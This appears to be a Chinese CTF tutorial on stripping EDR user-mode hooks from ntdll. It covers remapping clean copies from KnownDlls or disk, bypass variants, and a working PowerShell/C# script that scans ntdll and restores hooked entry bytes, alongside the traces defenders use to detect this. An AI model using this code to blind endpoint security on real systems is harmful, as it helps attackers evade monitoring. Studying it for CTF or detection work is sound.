---
title: "CTF Misc - 用户态 Hook 移除（Unhooking）与重映射"
categories: ["misc"]
topics:
  - "EDR 用户态 hook 落点"
  - "KnownDlls 节重映射"
  - "SEC_IMAGE 干净副本"
  - "导出表字节 diff"
  - "私有脏页与页属性"
  - "PE-sieve 模块一致性"
signals:
  - 'ntdll 的 Nt* 导出首字节为 E9/EB/0x68，与磁盘同 RVA 字节不一致'
  - 'ntdll 映像区 .text 页在 QueryWorkingSetEx 中 Shared 位为 0'
  - '同一 PID 下 ntdll 出现两份映射，其中一份不在 PEB 模块链表'
  - 'VirtualProtect 对 ntdll 映像节返回旧保护 PAGE_EXECUTE_READ 并改为 RWX'
  - 'PE-sieve 的 hooks 报告列出 ntdll 多个导出被 patch'
  - '线程起始地址不在任何已加载模块范围内（Get-InjectedThread 命中）'
  - 'ETW-TI 出现 TASK_MAPVIEW，目标进程对 \KnownDlls\ntdll.dll 建了第二个视图'
load_when: "发现 ntdll 首字节被改成 jmp、或调用被 EDR 记录时，判断该重映射干净副本、只恢复少数函数、还是干脆改走直接/间接系统调用时加载"
---

# CTF Misc - 用户态 Hook 移除（Unhooking）与重映射

> **适用版本**：Windows 10 22H2（19041–19045）、Windows 11 23H2/24H2（22631/26100）；EDR 用户态 inline hook 在 2019–2022 的主流产品中是主力，2023 年后逐步让位于内核回调与 ETW-TI，但仍普遍保留在 ntdll 的十余个敏感函数上。
> **最后更新**：2026-12-13
> **覆盖**：hook 的三种字节形态与落点清单、`\KnownDlls\ntdll.dll` 与磁盘 `SEC_IMAGE` 两条重映射路径及其重定位坑、导出表逐字节 diff 的扫描方法、unhook 之后为什么反而更显眼（私有脏页/影子映射/页属性）、PE-sieve 与 ETW-TI 的检测面。
> **参考**：MDSec 2020 年用户态 hook 绕过与直接系统调用分析、pe-sieve 与 hollows_hunter 文档、Microsoft Learn 的 `NtMapViewOfSection`/`NtCreateSection`/PE 格式文档。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Unhooking 的判定要点不是"有没有 hook"，而是"hook 落在谁身上、恢复之后还剩哪些遥测"。先确认三件事：被改的是哪几个导出、改动指向哪里、恢复会不会把页面变成私有脏页。

| 观察点 | 含义 | 下一步 |
|---|---|---|
| `NtCreateFile` 首字节 `E9` | 5 字节 `jmp rel32` 型 inline hook | 读 4 字节位移，算出跳转目标模块 |
| 首字节 `0x68` 且第 6 字节 `C3` | `push imm32; ret` 型 hook，无相对位移 | 反汇编 8 字节取绝对地址 |
| 首字节 `8B FF`（`mov edi,edi`）后仍有跳转 | hotpatch 型，改动在函数入口前 5 字节 | 从 `-5` 位置读 |
| `.text` 页 `Shared` 位为 0 | 映像页已被写，成为私有脏页 | 说明发生过 patch/unhook，`VirtualQuery` 看不出来 |
| 模块链表里 ntdll 只有一份，但 `VirtualQuery` 扫到第二个 IMAGE 区 | 影子映射（KnownDlls 重映射残留） | 用 PE-sieve `/modules` 交叉验证 |
| 导出前 8 字节与磁盘同 RVA 不一致 | 内存被改 | 逐函数 diff，见 Step 1 |
| `VirtualProtect` 对 `.text` 的旧保护是 `PAGE_EXECUTE_READ` | 正常状态；若返回 `RWX` 说明已有人改过 | 记录基线再动手 |
| jmp 目标页是匿名 `MEM_PRIVATE` | trampoline 落在私有内存，非 EDR 模块 | 高置信可疑，可能是二次 hook |

一条重要经验：**"内存里 ntdll 和磁盘不一样"本身不是结论**。Windows 的 hotpatch、CFG 位图、`Retpoline`、`KVA` 影子都可能造成差异，必须把差异定位到具体导出、再看跳转目标归属，才能判断是不是 EDR hook。

## 核心知识点

### hook 的三种字节形态与落点清单

EDR 在 ntdll 上做 inline hook，形态只有三种，识别靠前 8 字节：

| 形态 | 字节特征 | 长度 | 说明 |
|---|---|---|---|
| 相对跳转 | `E9 <rel32>` | 5 | 最常见，跳转目标 = 下一条指令地址 + rel32 |
| 绝对压栈返回 | `68 <imm32> C3` | 6 | 不依赖相对位移，`imm32` 即目标地址（32 位地址空间内） |
| 间接跳转 | `FF 25 <disp32>` | 6 | `jmp qword ptr [rip+disp32]`，目标在数据段，需再解一层 |

落点集中在十余个函数上：`NtCreateFile`、`NtAllocateVirtualMemory`、`NtProtectVirtualMemory`、`NtWriteVirtualMemory`、`NtReadVirtualMemory`、`NtCreateThreadEx`、`NtQueueApcThread`、`NtMapViewOfSection`、`NtOpenProcess`、`NtSetContextThread`、`NtResumeThread`，加上 `kernelbase!CreateFileW`（转发前的语义层）与 `LdrLoadDll`。之所以只 hook ntdll 就够，是因为 Win32 API 最终都转发到 ntdll，一处覆盖全路径。

未导出的内部函数也可能被 hook（例如 `LdrpLoadDll`），这类没有导出名可查，只能靠整段 `.text` 与磁盘 diff 发现。

### 从 `\KnownDlls` 重映射干净副本

`\KnownDlls` 是对象管理器里的一个目录，里面是 Session Manager 在启动时创建的内存节对象，`ntdll.dll` 对应的名字就是 `\KnownDlls\ntdll.dll`。取一份干净副本只需要读权限：

```
NtOpenSection(&hSec, SECTION_MAP_READ, L"\\KnownDlls\\ntdll.dll")
NtMapViewOfSection(hSec, NtCurrentProcess(), &pClean, 0, 0, NULL, &size, ViewShare, 0, PAGE_READONLY)
```

随后按 `.text` 的 `VirtualAddress`/`VirtualSize` 把 `pClean + VA` 拷回 `pReal + VA`。整条链没有管理员要求，这是它流行的原因。

坑在重定位。两次映射的基址不同，`.text` 里凡是绝对地址（跳转表项、`mov rax, imm64` 指向 `.rdata`）都会指向错误位置。x64 的 ntdll 绝大多数指令是 RIP-relative，所以"大部分函数能用"的错觉很强，直到某个走到绝对地址的分支才崩——典型崩点是异常分发与 `Rtlp*` 内部表。稳妥做法是读取 `.reloc` 并按 `delta = pReal - pClean` 修正，或者干脆只在同基址语义下使用（映射后先验证关键函数）。

写回时要把 `.text` 改成可写，这会带来两个后果：页保护从 `PAGE_EXECUTE_READ` 短暂变成 `PAGE_EXECUTE_READWRITE`（ETW-TI 的 `TASK_PROTECTVM` 会记一条），以及映像页被写后变成私有脏页（`QueryWorkingSetEx` 的 `Shared` 位变 0）。后者是检测 unhook 最稳的判据，因为它在操作结束后依然存在。

### 从磁盘 `SEC_IMAGE` 重映射

第二条路是让 loader 帮你做重定位：用 `NtCreateSection` 以 `SEC_IMAGE` 打开 `C:\Windows\System32\ntdll.dll`，再 `NtMapViewOfSection` 得到一份与真实加载语义一致的映像。

```
NtCreateSection(&hSec, SECTION_MAP_READ|SECTION_MAP_EXECUTE, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile)
NtMapViewOfSection(hSec, NtCurrentProcess(), &pClean, 0, 0, NULL, &size, ViewShare, 0, PAGE_READONLY)
```

文件句柄需要 `FILE_EXECUTE` 访问权限。与 KnownDlls 的取舍：

| 维度 | KnownDlls 重映射 | 磁盘 SEC_IMAGE |
|---|---|---|
| 权限 | 只需 `SECTION_MAP_READ` | 需要能读 `System32\ntdll.dll` 并以 `FILE_EXECUTE` 打开 |
| 重定位 | 需自己处理 `delta` | loader 完成，语义与真实加载一致 |
| 版本一致性 | 与当前进程同版本，天然对齐 | 同上（WRP 保护，磁盘文件可信） |
| 可疑度 | 进程内出现第二个 `\KnownDlls` 视图，ETW-TI 有 `TASK_MAPVIEW` | 多一个匿名 section 对象，`\Device\HarddiskVolume*` 文件映射 |
| 速度 | 快 | 略慢（要读文件） |

两者都会在进程里留下"第二份 ntdll 映像"，区别只是这份映像的来源对象。

### 导出表逐字节 diff

扫描逻辑很直白：解析 `IMAGE_EXPORT_DIRECTORY` 拿 `AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions`，筛出 `Nt*`/`Zw*`，读每个函数前 8 字节；再把 RVA 换成文件偏移（`PointerToRawData + (RVA - VirtualAddress)`），与磁盘上的同位置字节比较。

判定表沿用上一节的三种形态，另外补两条：`4C 8B D1 B8` 是原始 stub 前导（`mov r10, rcx; mov eax, imm32`），说明没被动过；`48 B8` 开头是 `mov rax, imm64`，通常是 EDR 用来跳到 64 位绝对地址的变体。

diff 结果要分三类落表：**只改了首字节且目标是模块**（普通 inline hook）、**改到了函数体中部**（deep hook，常见于在 syscall 指令前插桩）、**整段不一致**（已有别人做过 unhook 或踩踏）。三类的处置完全不同：第一类可以整段恢复，第二类恢复会连带抹掉 EDR 的桩、反而更容易被自检发现，第三类要先确认是谁改的。

### 为什么 unhook 之后反而更显眼

Unhook 的收益在下降、成本在上升，原因全在副作用上：

- **私有脏页**：写过的 `.text` 页 `Shared` 位为 0，扫描器一次 `QueryWorkingSetEx` 就能列出所有"被写过的映像页"。
- **影子映射**：进程里多一份 ntdll 视图，`VirtualQuery` 扫出的 IMAGE 区数量与模块链表数量对不上。
- **页属性窗口**：`VirtualProtect` 到 RWX 的瞬间会被 ETW-TI 的 `TASK_PROTECTVM` 记录，事件里带 `BaseAddress`/`RegionSize`/`ProtectionMask`。
- **模块完整性**：恢复的是"干净代码"，但恢复动作本身让内存与磁盘的哈希从"不一致"变成"一致但页私有"，PE-sieve 的 `hooks`/`shellc` 报告一样能看出来。

对比之下，直接/间接系统调用不碰任何映像页，代价转移到调用栈上（见《直接与间接系统调用》一篇）。这就是 2023 年之后 unhook 使用率下降的直接原因。

### 何时不该 unhook

如果只需要绕过一两个函数，unhook 整段 `.text` 是用力过猛。更便宜的替代依次是：找未被 hook 的等价导出（同功能的另一个 `Nt*`）、从 `win32u.dll`/`kernelbase.dll` 取转发路径、只在调用点改参数而不恢复代码、直接用 indirect syscall。真正需要整段恢复的场景只有一种：EDR 在十几个函数上都下了 hook，且目标操作会连续触发其中多个。

反过来，EDR 只做 deep hook（在 `syscall` 指令前插桩）时，恢复函数入口没有任何作用，还会破坏 EDR 的预期状态——这种情形应当直接走 syscall，而不是继续在 ntdll 上加戏。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（hook 的三种字节形态、`\KnownDlls` 重映射语义、`.reloc` 与 `delta` 修正规则是否仍成立）｜L2 实现/库层（`NtMapViewOfSection`/`NtCreateSection` 的 API 语义、pe-sieve 0.3.x 的 `/hooks`/`/shellc` 判读口径）｜L3 工具/环境层（Windows 11 24H2/26100 的 VBS 与内存完整性、ETW-TI 消费端的 ELAM 门槛、PowerShell 语言模式）｜L4 题型/出题层（题面是"给你一个被 hook 的进程"还是"给 hook 清单与日志让你判断要不要 unhook"）；越靠 L3 越容易被一次系统默认策略整体带走。
- **L1｜ntdll 入口的三种 inline hook 形态（`E9 rel32`、`68 imm32 C3`、`FF 25 disp32`）**：仍然成立。Windows 11 24H2（26100）与 Server 2025 上 `Nt*` 的原始 stub 前导仍是 `4C 8B D1 B8`，形态判定只看入口前 8 字节、与 build 号无关；把 `Bytes('ntdll.dll', fn, 8)` 的十六进制与正文形态表对照即可，别用"内存与磁盘不一致"直接下结论。
- **L1｜`\KnownDlls\ntdll.dll` 重映射与 `.reloc` 修正**：条件可用。该节对象在 19045/22631/26100 上仍可由 `NtOpenSection` 以 `SECTION_MAP_READ` 取得，但两次映射基址不同，`.text` 里的绝对地址引用必须按 `delta` 修 `.reloc`；正文"大部分函数能用"的错觉仍会出现在异常分发与 `Rtlp*` 内部表上，恢复后先压测 `NtCreateFile` 再继续。
- **L2｜磁盘副本 `NtCreateSection(SEC_IMAGE)` 路径**：条件可用。Win11 24H2 仍要求以 `FILE_EXECUTE` 打开 `System32\ntdll.dll`，WRP 只保证文件不被改写、不保证 EDR 不拦读；它的优势仍是"loader 帮你重定位"，代价是进程里多一个文件映射对象，`/modules` 与 `VirtualQuery` 都能看到第二份 IMAGE 视图。
- **L2｜pe-sieve 0.3.x 的检测面**：仍然成立。`/hooks` `/shellc` `/modules` 与新版 `--hooks` 两套写法都接受，核心判据仍是 `QueryWorkingSetEx` 的 `Shared=0`（私有脏页）在操作结束后持续存在；正文 Step 5 用它量化"有多显眼"依然有效，只是注入式扫描在 26100 + 实时保护下更容易被拦，失败就转外部分析或离线镜像。
- **L3｜ETW-TI 消费端门槛**：窗口收窄。`Microsoft-Windows-Threat-Intelligence` 的 `TASK_PROTECTVM`/`TASK_MAPVIEW` 只对 ELAM 签名并注册为 PPL 的消费端开放，普通管理员进程开不了这个会话；CTF 环境通常没有这类消费端，正文 Step 5 的 `Get-WinEvent` 只能查 Sysmon 7/8/10 近似事件，不能据此下"没有痕迹"的结论。
- **L3｜Windows 11 22H2 起新装机默认启用 VBS/内存完整性**：条件可用。2022-10 之后的新装系统默认开虚拟化安全，内核对未签名驱动与内核可写可执行页更严；本文纯用户态的扫描与恢复不受影响，但任何把 unhook 与驱动/内核回调结合的变体，要先确认 HVCI 状态，否则在加载阶段就失败。
- **L3｜PowerShell 语言模式与 `Add-Type`**：条件可用。正文 `NtdllScan.ps1` 靠 `Add-Type` 现场编译 C#，在 WDAC/AppLocker 把 PowerShell 切到 ConstrainedLanguage 的镜像上会直接失败；先看 `$ExecutionContext.SessionState.LanguageMode`，是 `ConstrainedLanguage` 就改用预编译的小工具或 `csc` 交叉编译后投递。
- **L4｜题型判据**：窗口收窄但未消失。2023 年后"整段恢复 ntdll 拿 flag"的题变少，更多是"给 hook 清单/ETW 日志，判断该 unhook、只恢复少数函数还是走 direct syscall"；正文"何时不该 unhook"那一节反而是当前最常用的部分，题面只要求绕过一两个函数时先考虑等价导出与 indirect syscall。
- **验证**：`(Get-Item $env:SystemRoot\System32\ntdll.dll).VersionInfo.FileVersion` 记下 build，再跑 `[W.Nt]::Scan()` 与 `[W.Nt]::PageInfo('ntdll.dll','NtCreateFile')`，未改动导出前 8 字节应为 `4C 8B D1 B8` 且 `Shared=1`；随后 `.\pe-sieve.exe /pid $PID /hooks /out .\sieve.json` 的清单要与 `Scan()` 对得上，对不上就是 pe-sieve 版本太旧或 hook 落在 `kernelbase`。

## 攻击链与解题流程

### Step 1 枚举被 hook 的导出并记录基线

**目的**：拿到"哪些函数被改、改成什么形态"的清单，作为后续恢复与回滚的基线。

**命令**：

```powershell
# 依赖「工具与脚本模板」里的 NtdllScan.ps1（定义 [W.Nt]）
. .\NtdllScan.ps1
([W.Nt]::Scan()).Count; [W.Nt]::Scan() | Format-Table -AutoSize   # 只列被改的导出：Name/Addr/Bytes/Form
[W.Nt]::PageInfo('ntdll.dll','NtCreateFile')   # 页保护、Shared 位、RegionSize
```

**失败分支**：`Scan()` 抛 `export not found`，说明当前进程位数与模块不匹配（32 位进程要传 `SysWOW64` 的 ntdll），先确认 `[Environment]::Is64BitProcess`；若 `Scan()` 返回空但调用明显被记录，说明 EDR 用的是 IAT 重定向或 deep hook，转 Step 2 的整段 diff；若读取地址抛 `AccessViolation`，改用独立编译的小工具以免受 PowerShell 自身 hook 干扰。

### Step 2 判定 hook 类型与跳转目标归属

**目的**：区分"入口 inline hook""函数体 deep hook""IAT 重定向"，决定恢复范围与是否值得恢复。

**命令**：

```powershell
. .\NtdllScan.ps1
$p = [W.Nt]::AddrOf('NtProtectVirtualMemory'); $b = [W.Nt]::Bytes('ntdll.dll','NtProtectVirtualMemory',8)
$b -join ' '                                  # E9=inline jmp；68=push/ret；FF 25=间接
if ($b[0] -eq 0xE9) { $t = $p.ToInt64() + 5 + [BitConverter]::ToInt32($b,1) }
elseif ($b[0] -eq 0xFF) { $d = [BitConverter]::ToInt32($b,2); $t = [System.Runtime.InteropServices.Marshal]::ReadInt64([IntPtr]($p.ToInt64()+6+$d)) }
else { $t = [BitConverter]::ToInt32($b,1) }
(Get-Process -Id $PID).Modules | Where-Object {
  $t -ge $_.BaseAddress.ToInt64() -and $t -lt $_.BaseAddress.ToInt64() + $_.ModuleMemorySize
} | Select-Object ModuleName, FileVersion
```

**失败分支**：`Bytes` 首字节是 `4C 8B D1 B8`（原始 stub）但调用仍被记录，说明 hook 在别处（`kernelbase` 或 IAT），改用 `Get-Process` 模块列表核对是否有非 Microsoft 的 EDR DLL 被加载；`$t` 落在 `Modules` 之外（上式为 $null）表示目标在匿名页，属于高置信可疑，不要贸然恢复；`FF 25` 形态解出的 `$t` 仍是模块内地址时，说明还有第二层 trampoline，需要 `Bytes` 读 16 字节再解一次。

### Step 3 选择重映射源与准备写权限

**目的**：在 KnownDlls 与磁盘 `SEC_IMAGE` 之间选一条，并确认写 `.text` 的权限链通。

**命令**：

```powershell
# 1) KnownDlls 是否预映射该模块（注册表里列名才算数）
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs' -ErrorAction SilentlyContinue |
  Select-Object -Property ntdll*, DllDirectory
# 2) 磁盘副本可用性与版本（决定能否按文件字节回填）
Get-Item "$env:SystemRoot\System32\ntdll.dll" | Select-Object Length, LastWriteTime, @{n='Ver';e={$_.VersionInfo.FileVersion}}
# 3) 当前入口页的保护位（R 还是 RX）
[W.Nt]::PageInfo('ntdll.dll','NtCreateFile')
```

**失败分支**：注册表里没有 `ntdll` 键值（老 build 或已被精简），说明 `\KnownDlls\ntdll.dll` 不保证存在，手工 `NtOpenSection` 会拿 `STATUS_OBJECT_NAME_NOT_FOUND`（0xC0000034），改走磁盘 `SEC_IMAGE`；`Get-Item` 抛 `Access to the path ... is denied`，说明文件被 WRP/EDR 保护，只能用 KnownDlls 或进程内的其他干净副本；`PageInfo` 报 `Protect=0x2`（R）说明连写权限都要先抢，先做 `VirtualProtect` 试探再决定路线。

### Step 4 执行恢复并验证调用是否还被记录

**目的**：把干净字节写回，同时在同一个进程里验证"恢复后 EDR 是否还能看到这次调用"。

**命令**：

```powershell
. .\NtdllScan.ps1
[W.Nt]::Restore('NtCreateFile', 16)                   # 按磁盘字节回填入口，返回写入偏移
[W.Nt]::Bytes('ntdll.dll','NtCreateFile',8) -join ' ' # 期望回到 4C 8B D1 B8
[W.Nt]::Scan() | Format-Table -AutoSize               # 期望列表变短
[W.Nt]::PageInfo('ntdll.dll','NtCreateFile')          # 关注 Shared 位与 Protect
[System.IO.File]::ReadAllText("$env:SystemRoot\win.ini") | Out-Null   # 触发敏感调用，看 ETW-TI 是否仍有记录
```

**失败分支**：`Restore` 抛 `VirtualProtect failed`，说明页保护改不动，改用 `NtProtectVirtualMemory` 或放弃；恢复后 `PageInfo` 的 `Shared` 仍为 1 且 `Scan` 仍报 hook，说明写错了模块基址（`GetModuleHandle` 拿到的是另一份映像），先打印 `BaseAddress` 核对；若恢复后进程立刻崩溃，说明回填长度越过入口边界、覆盖了后续指令，把 `n` 从 16 降到 5（只覆盖 `E9 rel32`）重试。

### Step 5 检测侧核对：确认自己有多显眼

**目的**：用攻击方也能跑的工具量化痕迹，判断这套操作在目标环境里是否还划算。

**命令**：

```powershell
# pe-sieve 只读扫描（旧版用 /，新版也接受 --）
.\pe-sieve.exe /pid $PID /hooks /shellc /modules /out .\sieve.json
Get-Content .\sieve.json -Raw | ConvertFrom-Json | Select-Object -ExpandProperty scans
# ETW-TI 侧：若本机有消费端，过滤 TASK_PROTECTVM / TASK_MAPVIEW
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 50 -ErrorAction SilentlyContinue |
  Where-Object Id -in 7,8,10 | Select-Object TimeCreated, Id, Message
```

**失败分支**：`pe-sieve` 报 `Could not load the DLL` 或被杀，说明 EDR 拦了注入式扫描，改用外部分析（挂起进程/离线镜像）；`sieve.json` 里 `hooks` 为空但 `Scan()` 明明有差异，说明 pe-sieve 版本太旧不识别该 hook 形态，换新版或手工 diff；`Get-WinEvent` 无 Sysmon 通道时不要下"无痕迹"结论，改查 ETW-TI 消费端。

## 常见变体与绕过

1. **KnownDlls 整段重映射** → 适用条件：`\KnownDlls\ntdll.dll` 存在；与主线差异：一次恢复全部导出，但重定位需处理，且留下第二份映像。
2. **只恢复被 hook 的少数函数** → 适用条件：hook 列表短；与主线差异：改动面最小，私有脏页只有几页，隐蔽性更好。
3. **磁盘 `SEC_IMAGE` 重映射** → 适用条件：能读 `System32\ntdll.dll`；与主线差异：loader 负责重定位，稳定性高，但多一个文件映射对象。
4. **手工解析导出并直接调用未 hook 的等价函数** → 适用条件：存在同功能替代导出；与主线差异：完全不改内存，只改调用点。
5. **从 `win32u.dll` 取等价 `Nt*` 桩** → 适用条件：目标 syscall 有 GUI 版本；与主线差异：`win32u` 通常不被 hook，但 syscall 号偏移不同。
6. **hook the hook：改 EDR trampoline 的跳转目标** → 适用条件：知道 EDR 桩地址；与主线差异：保留 hook 的"外观"，把判定函数换成空实现，风险是与 EDR 自检直接冲突。
7. **硬件断点替代 unhook** → 适用条件：能 P/Invoke、目标线程可控；与主线差异：零代码页修改，但 DR 寄存器有限且按线程生效。
8. **只对 EDR 不监控的函数做恢复** → 适用条件：已摸清 EDR 的 hook 清单；与主线差异：收益集中在少数调用，破坏面最小。
9. **改走 direct/indirect syscall** → 适用条件：能自建 stub 或找到 `syscall` gadget；与主线差异：彻底不碰映像页，代价转移到调用栈。

## 工具与脚本模板

| 工具 | 版本区间 | 用途与关键参数 | 已知被杀/检测特征 |
|---|---|---|---|
| `pe-sieve` | 0.3.x | `/pid <PID> /hooks /shellc /modules /out <json>` | 注入式扫描会被 EDR 拦，只读扫描留进程访问事件 |
| `hollows_hunter` | 0.3.x | 全量扫进程，输出可疑模块与 patch | 同上，且会枚举全部进程 |
| `System Informer` | 3.x | 看模块基址、页属性、线程起始地址 | 工具自身常被标记 |
| `x64dbg` | 2023+ 构建 | 手工核对 stub 前 8 字节与跳转目标 | 调试器附加触发反调试 |
| `WinDbg` | 10.x | `lm`、`!dh`、`!address` 看模块与页 | 内核调试需额外配置 |
| `dumpbin` | VS 2019/2022 | `/exports` 拿导出 RVA，与内存对照 | 无 |
| `Get-InjectedThread` | 2019+ | 按线程起始地址找非模块线程 | 需要管理员读线程上下文 |
| `Sysmon` | 14.x/15.x | 事件 7（ImageLoad）、8/10（注入相关） | 配置缺失即盲区 |
| `API Monitor` | 2.0 | 观察 `Nt*` 调用与返回值 | 需注入 |
| `Volatility 3` | 2.x | 离线镜像里比对模块与内存页 | 仅事后分析 |

下面脚本用固定函数清单做入口扫描，避免解析整张导出表；`PageInfo` 用 `QueryWorkingSetEx` 判断私有脏页，这是 `VirtualQuery` 看不到的。

```powershell
# NtdllScan.ps1 —— I/O：Scan 返回对象数组，Restore 改写当前进程 ntdll 入口字节
Add-Type -Namespace W -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;

public static class Nt {
  [StructLayout(LayoutKind.Sequential)]
  public struct MBI {
    public IntPtr Base; public IntPtr AllocBase; public uint AllocProtect; public uint Pad0;
    public UIntPtr RegionSize; public uint State; public uint Protect; public uint Type; public uint Pad1;
  }
  [StructLayout(LayoutKind.Sequential)]
  public struct WS_EX {
    public IntPtr VirtualAddress; public IntPtr Flags;
  }

  [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
  static extern IntPtr GetModuleHandle(string n);
  [DllImport("kernel32.dll", CharSet = CharSet.Ansi)]
  static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32.dll")]
  static extern UIntPtr VirtualQuery(IntPtr a, out MBI mbi, UIntPtr len);
  [DllImport("kernel32.dll")]
  static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint old);
  [DllImport("psapi.dll", SetLastError = true)]
  static extern bool QueryWorkingSetEx(IntPtr proc, IntPtr info, uint len);
  [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
  static extern uint GetModuleFileName(IntPtr h, System.Text.StringBuilder s, uint n);

  static readonly string[] Targets = {
    "NtCreateFile","NtOpenProcess","NtAllocateVirtualMemory","NtProtectVirtualMemory",
    "NtWriteVirtualMemory","NtReadVirtualMemory","NtCreateThreadEx","NtQueueApcThread",
    "NtMapViewOfSection","NtSetContextThread","NtResumeThread","NtCreateUserProcess",
    "NtOpenSection","NtUnmapViewOfSection","LdrLoadDll"
  };

  static IntPtr Addr(string mod, string fn) {
    IntPtr h = GetModuleHandle(mod);
    if (h == IntPtr.Zero) throw new ArgumentException("module not loaded: " + mod);
    IntPtr p = GetProcAddress(h, fn);
    if (p == IntPtr.Zero) throw new ArgumentException("export not found: " + fn);
    return p;
  }

  public static byte[] Bytes(string mod, string fn, int n) {
    var b = new byte[n];
    Marshal.Copy(Addr(mod, fn), b, 0, n);
    return b;
  }

  public static IntPtr AddrOf(string fn) { return Addr("ntdll.dll", fn); }

  static string Form(byte[] b) {
    if (b[0] == 0xE9 || b[0] == 0xEB) return "HOOK_JMP";
    if (b[0] == 0x68 && b.Length > 5 && b[5] == 0xC3) return "HOOK_PUSH_RET";
    if (b[0] == 0xFF && b[1] == 0x25) return "HOOK_INDIRECT";
    if (b[0] == 0x4C && b[1] == 0x8B && b[2] == 0xD1) return "CLEAN";
    return "UNKNOWN";
  }

  public static object[] Scan() {
    var list = new List<object>();
    foreach (var fn in Targets) {
      try {
        var p = Addr("ntdll.dll", fn);
        var b = new byte[8];
        Marshal.Copy(p, b, 0, 8);
        string f = Form(b);
        if (f == "CLEAN") continue;
        list.Add(new { Name = fn, Addr = p, Bytes = BitConverter.ToString(b), Form = f });
      } catch { }
    }
    return list.ToArray();
  }

  public static string PageInfo(string mod, string fn) {
    IntPtr p = Addr(mod, fn);
    MBI m;
    VirtualQuery(p, out m, (UIntPtr)Marshal.SizeOf(typeof(MBI)));
    IntPtr ws = Marshal.AllocHGlobal(48);
    string shared = "n/a";
    try {
      Marshal.WriteIntPtr(ws, 0, p);
      if (QueryWorkingSetEx(System.Diagnostics.Process.GetCurrentProcess().Handle, ws, 48)) {
        ulong flags = (ulong)Marshal.ReadInt64(ws, 8);
        shared = ((flags >> 9) & 1) == 1 ? "Shared=1" : "Shared=0 (私有脏页)";
      }
    } finally { Marshal.FreeHGlobal(ws); }
    return String.Format("Base=0x{0:X} Protect=0x{1:X} Type={2} {3}",
      (long)m.Base, m.Protect, m.Type, shared);
  }

  // 从磁盘副本按节表把入口前 n 字节写回；入口字节与位置无关（rel32），不需要重定位
  public static string Restore(string fn, int n) {
    IntPtr p = Addr("ntdll.dll", fn), mod = GetModuleHandle("ntdll.dll");
    var sb = new System.Text.StringBuilder(300); GetModuleFileName(mod, sb, 300);
    byte[] f = System.IO.File.ReadAllBytes(sb.ToString());
    long rva = p.ToInt64() - mod.ToInt64(), nt = BitConverter.ToInt32(f, 0x3C), off = -1;
    int nsec = BitConverter.ToUInt16(f, (int)nt + 6), opt = BitConverter.ToUInt16(f, (int)nt + 20);
    for (int i = 0, s = (int)(nt + 24 + opt); i < nsec; i++, s += 40) {
      long va = BitConverter.ToUInt32(f, s + 12);
      if (rva >= va && rva < va + BitConverter.ToUInt32(f, s + 8)) {
        off = BitConverter.ToUInt32(f, s + 20) + (rva - va); break;
      }
    }
    if (off < 0) throw new ArgumentException("no section maps " + fn);
    uint prev;
    if (!VirtualProtect(p, (UIntPtr)n, 0x40, out prev)) throw new InvalidOperationException("VirtualProtect failed");
    Marshal.Copy(f, (int)off, p, n);
    VirtualProtect(p, (UIntPtr)n, prev, out prev);
    return String.Format("restored {0} bytes from file offset 0x{1:X}", n, off);
  }
}
'@
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 以为 `VirtualQuery` 的 `Type` 会变成 `MEM_PRIVATE` | COW 之后仍是 `MEM_IMAGE`，误判"没被改" | 用 `QueryWorkingSetEx` 看 `Shared` 位，脚本的 `PageInfo` 已实现 |
| 重映射后未处理重定位 | 大部分调用正常，走到某个分支就崩 | 对 `NtCreateFile`/`Rtlp*` 连续调用压测，崩溃点即绝对地址引用 |
| 恢复整段 `.text` 抹掉 deep hook | 恢复后 EDR 自检立刻报模块完整性异常 | 先 `Scan()` 区分入口 hook 与中部改动，只恢复入口 5 字节 |
| 在错误模块基址上写 | `Restore` 返回写入偏移但 `Scan` 仍报 hook | 打印 `GetModuleHandle("ntdll.dll")` 与 `(Get-Process $PID).Modules` 的 `BaseAddress` 对照 |
| 只恢复 ntdll 却仍有记录 | `Nt*` 干净了，`kernelbase!CreateFileW` 仍被 hook | 对 `kernelbase`/`kernel32` 的同名导出再做一次形态判定 |
| 认为 KnownDlls 一定存在 | 手工 `NtOpenSection` 报 `0xC0000034` | 先查 `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs` 是否有 `ntdll` 值，失败转磁盘 `SEC_IMAGE` |
| 用 pe-sieve 旧版判定"无 hook" | 新版能识别的 `FF 25` 形态旧版漏报 | 对比 `Scan()` 输出与 pe-sieve 报告，版本过低就升级 |

## 进阶方向

1. 读 `NtMapViewOfSection` 的 `ViewShare`/`AllocationType` 语义，理解为什么"第二次映射 ntdll"在内核侧是可枚举的，以及 EDR 用什么字段区分影子视图。
2. 研究 `.reloc` 在 ntdll 里的实际分布：统计 `.text` 中绝对地址引用的密度，评估"不修重定位"的崩溃概率，建立可选的重定位修复路径。
3. 对比 `QueryWorkingSetEx`、`VirtualQuery`、`NtQueryVirtualMemory` 三个视角下"私有脏页"的表现，找出哪一层最难伪造。
4. 读 EDR 侧公开的 unhook 检测规则（模块哈希比对、私有页扫描、影子映射枚举），把本文的三种路径逐条映射到规则上。

## 参考来源

- [Bypassing User-Mode Hooks and Direct Invocation of System Calls for Red Teams](https://www.mdsec.co.uk/2020/12/bypassing-user-mode-hooks-and-direct-invocation-of-system-calls-for-red-teams/) （访问于 2026-12-13）
- [pe-sieve](https://github.com/hasherezade/pe-sieve) （访问于 2026-12-13）
- [hollows_hunter](https://github.com/hasherezade/hollows_hunter) （访问于 2026-12-13）
